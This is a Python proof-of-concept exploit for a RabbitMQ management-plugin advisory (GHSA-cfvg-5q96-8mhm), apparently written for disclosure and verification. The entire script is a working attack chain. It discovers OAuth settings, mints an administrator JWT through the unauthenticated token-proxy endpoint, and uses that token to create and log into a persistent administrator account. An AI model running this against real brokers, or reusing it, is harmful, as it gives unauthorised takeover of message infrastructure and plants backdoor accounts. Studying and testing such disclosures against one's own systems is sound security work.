#!/usr/bin/env python3
"""
PoC: RabbitMQ Management OAuth2 token-proxy unauthenticated token mint
GHSA-cfvg-5q96-8mhm (fixed in 4.4.1, PR #17937).

Vulnerable versions: 4.4.0, 4.3.3-4.3.7, 4.2.9-4.2.12.
Preconditions: management plugin + rabbitmq_auth_backend_oauth2 enabled;
management.oauth_provider_url / oauth_client_id / oauth_client_secret
configured; an IdP that allows client_credentials for that client; the
management port reachable from where you run this script.

Chain: 1) unauthenticated POST to the token proxy mints an admin JWT (the
broker injects its own client_secret)  2) the JWT is administrator on
/api/whoami  3) create a persistent admin account  4) log in with it.

The OAuth2 client-id and resource-server id are auto-discovered from the
management UI's /js/oidc-oauth/bootstrap.js (fetchable without auth). The
discovered client-id is the one the broker holds a client_secret for, so the
mint works on any documented setup without knowing deployment-specific
names. Explicit --rs-id / --client-id override discovery; if discovery
fails, the documented defaults (rabbitmq / my_spa_client) are used.

Output shows the attack principle, one compact block per step. The target
host is never printed. Machine verdict: STEP lines + POC_PASS /
POC_FAIL:<step>, exit 0/1. -q prints only the machine stream.

Usage: python3 poc.py -t http://<TARGET>:18181
       [--rs-id <auto|explicit>] [--client-id <auto|explicit>]
       [--marker-user poc] [--marker-pass <pw>] [--timeout 15] [-q]
"""

import argparse
import base64
import json
import re
import secrets
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

JWT_RE = re.compile(r"^[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+$")
BAR = "=" * 74


def http(method, url, headers=None, data=None, timeout=15):
    req = urllib.request.Request(url, data=data, method=method)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def jwt_seg(token, idx):
    p = token.split(".")[idx]
    p += "=" * (-len(p) % 4)
    return json.loads(base64.urlsafe_b64decode(p))


def trunc(s, n=24):
    return s[:n] + "..." if len(s) > n else s


def disp(url):
    """Display only: show the path, never the -t host (requests unaffected)."""
    return urllib.parse.urlparse(url).path or "/"


def discover(base, timeout):
    """Pull the SSO bootstrap config and extract rs-id / client-id."""
    url = f"{base}/js/oidc-oauth/bootstrap.js"
    st, txt = http("GET", url, None, None, timeout)
    if st != 200:
        return None
    m = re.search(r"set_oauth_settings\((\{.*?\})\)", txt, re.S)
    if not m:
        return None
    try:
        cfg = json.loads(m.group(1))
    except Exception:
        return None
    servers = cfg.get("oauth_resource_servers") or {}
    if not servers:
        return None
    rid = next(iter(servers))
    rcfg = servers.get(rid) or {}
    for k, scfg in servers.items():
        if isinstance(scfg, dict) and scfg.get("use_token_endpoint_proxy"):
            rid, rcfg = k, scfg
            break
    cid = rcfg.get("oauth_client_id") or cfg.get("oauth_client_id")
    return (rid, cid) if rid and cid else None


def main():
    ap = argparse.ArgumentParser(description="GHSA-cfvg-5q96-8mhm PoC")
    ap.add_argument("-t", "--target", required=True,
                    help="RabbitMQ management base URL, e.g. http://<TARGET>:18181")
    ap.add_argument("--rs-id", default=None,
                    help="oauth resource server id (default: auto-discovered "
                         "from /js/oidc-oauth/bootstrap.js, else rabbitmq)")
    ap.add_argument("--client-id", default=None,
                    help="OAuth2 client id (default: auto-discovered "
                         "from /js/oidc-oauth/bootstrap.js, else my_spa_client)")
    ap.add_argument("--marker-user", default="pcaprun",
                    help="admin user created as proof (default: pcaprun)")
    ap.add_argument("--marker-pass", default=None,
                    help="password for marker user (default: random per run)")
    ap.add_argument("--timeout", type=int, default=15)
    ap.add_argument("-q", "--quiet", action="store_true",
                    help="bare machine-readable output only")
    a = ap.parse_args()

    v = not a.quiet
    base = a.target.rstrip("/")
    results = []

    def record(step, ok, detail):
        results.append(ok)
        print(f"STEP {step} {'PASS' if ok else 'FAIL'}: {detail}")

    rs_id, client_id = a.rs_id, a.client_id
    if rs_id is None and client_id is None:
        found = discover(base, a.timeout)
        if found:
            rs_id, client_id = found
        else:
            rs_id, client_id = "rabbitmq", "my_spa_client"
    else:
        rs_id = rs_id or "rabbitmq"
        client_id = client_id or "my_spa_client"

    if v:
        print(BAR)
        print("GHSA-cfvg-5q96-8mhm PoC — unauthenticated admin-token mint via"
              " the management OAuth2 token proxy")
        print("target : <TARGET> (host hidden; set with -t)")
        print(f"rs-id  : {rs_id}   client-id: {client_id}")
        print(BAR)
        if a.rs_id is None and a.client_id is None:
            if found:
                print(f"[*] rs-id/client-id auto-discovered via unauthenticated "
                      f"GET {disp(f'{base}/js/oidc-oauth/bootstrap.js')}")
            else:
                print("[!] auto-discovery failed; using defaults "
                      "rs-id=rabbitmq client-id=my_spa_client")

    # 1. mint: no Authorization header, no client_secret in body
    url = f"{base}/js/oidc-oauth/token-endpoint/{rs_id}"
    body = urllib.parse.urlencode(
        {"grant_type": "client_credentials", "client_id": client_id}).encode()
    if v:
        print(f"\n[STEP 1] POST {disp(url)}   (no credentials at all)")
        print(f"         body: {body.decode()}")
    st, txt = http("POST", url, {"Content-Type": "application/x-www-form-urlencoded"},
                   body, a.timeout)
    token, jti = "", ""
    ok = False
    try:
        j = json.loads(txt)
        token = j.get("access_token", "")
        ok = (st == 200 and JWT_RE.fullmatch(token) is not None)
        if ok:
            jti = jwt_seg(token, 1).get("jti", "?")
    except Exception as e:
        ok = False
        txt += f" | parse: {e}"
    if v:
        print(f"<< {st}")
        if ok:
            hdr = jwt_seg(token, 0)
            pl = jwt_seg(token, 1)
            remain = int(pl.get("exp", 0)) - int(time.time())
            print("   admin JWT minted through the broker's own client identity:")
            print(f"   alg={hdr.get('alg')}  aud={pl.get('aud')}  azp={pl.get('azp')}")
            print(f"   scope={pl.get('scope')}  jti={pl.get('jti')}  ttl={remain}s")
    record(1, ok, f"mint http={st} jwt3seg={JWT_RE.fullmatch(token) is not None} "
                  f"token={token[:16]}... jti={jti}")
    if not ok:
        print("POC_FAIL:mint")
        sys.exit(1)

    h = {"Authorization": f"Bearer {token}"}

    # 2. whoami with the minted JWT
    if v:
        print(f"\n[STEP 2] GET {disp(f'{base}/api/whoami')}   (Bearer <step-1 JWT>)")
    st, txt = http("GET", f"{base}/api/whoami", h, None, a.timeout)
    ok = False
    tags = []
    who = {}
    try:
        who = json.loads(txt)
        tags = who.get("tags", [])
        ok = st == 200 and "administrator" in tags
    except Exception:
        pass
    if v:
        print(f"<< {st} tags={tags}   -> the token is administrator on the management API")
    record(2, ok, f"whoami http={st} tags={tags} name={who.get('name', '-') if st == 200 else '-'}")
    if not ok:
        print("POC_FAIL:whoami")
        sys.exit(1)

    # 3. create a persistent admin account with the same JWT
    pwd = a.marker_pass or secrets.token_hex(12)
    if v:
        print(f"\n[STEP 3] PUT {disp(f'{base}/api/users/{a.marker_user}')}   "
              '(body: {"password":"<random>","tags":["administrator"]})')
    st, txt = http("PUT", f"{base}/api/users/{a.marker_user}", dict(h, **{
        "Content-Type": "application/json"}),
        json.dumps({"password": pwd, "tags": ["administrator"]}).encode(), a.timeout)
    ok = st in (201, 204)
    if v:
        sem = "created" if st == 201 else "updated (idempotent)"
        print(f"<< {st} ({sem})   -> management-plane takeover persisted")
    record(3, ok, f"PUT /api/users/{a.marker_user} http={st} (201/204 = created/updated)")
    if not ok:
        print("POC_FAIL:create_user")
        sys.exit(1)

    # 4. log in as the created account (basic auth, internal backend)
    cred = base64.b64encode(f"{a.marker_user}:{pwd}".encode()).decode()
    if v:
        print(f"\n[STEP 4] GET {disp(f'{base}/api/whoami')}   (Basic <marker-user>:<pw>)")
    st, txt = http("GET", f"{base}/api/whoami",
                   {"Authorization": f"Basic {cred}"}, None, a.timeout)
    ok = False
    who2 = {}
    try:
        who2 = json.loads(txt)
        ok = st == 200 and "administrator" in who2.get("tags", [])
    except Exception:
        pass
    if v:
        print(f"<< {st} tags={who2.get('tags', [])}   -> standalone admin login works")
    record(4, ok, f"login {a.marker_user} http={st} tags={who2.get('tags', [])}")

    if v:
        print("\n[summary] unauthenticated POST -> broker injects its own "
              "oauth_client_secret and relays to the IdP -> admin-scope JWT")
        print("          root cause: token proxy has no is_authorized/3 and no "
              "grant-type filter; fixed in 4.4.1 (PR #17937)")
    if not ok:
        print("POC_FAIL:login")
        sys.exit(1)

    print("POC_PASS")
    sys.exit(0)


if __name__ == "__main__":
    main()
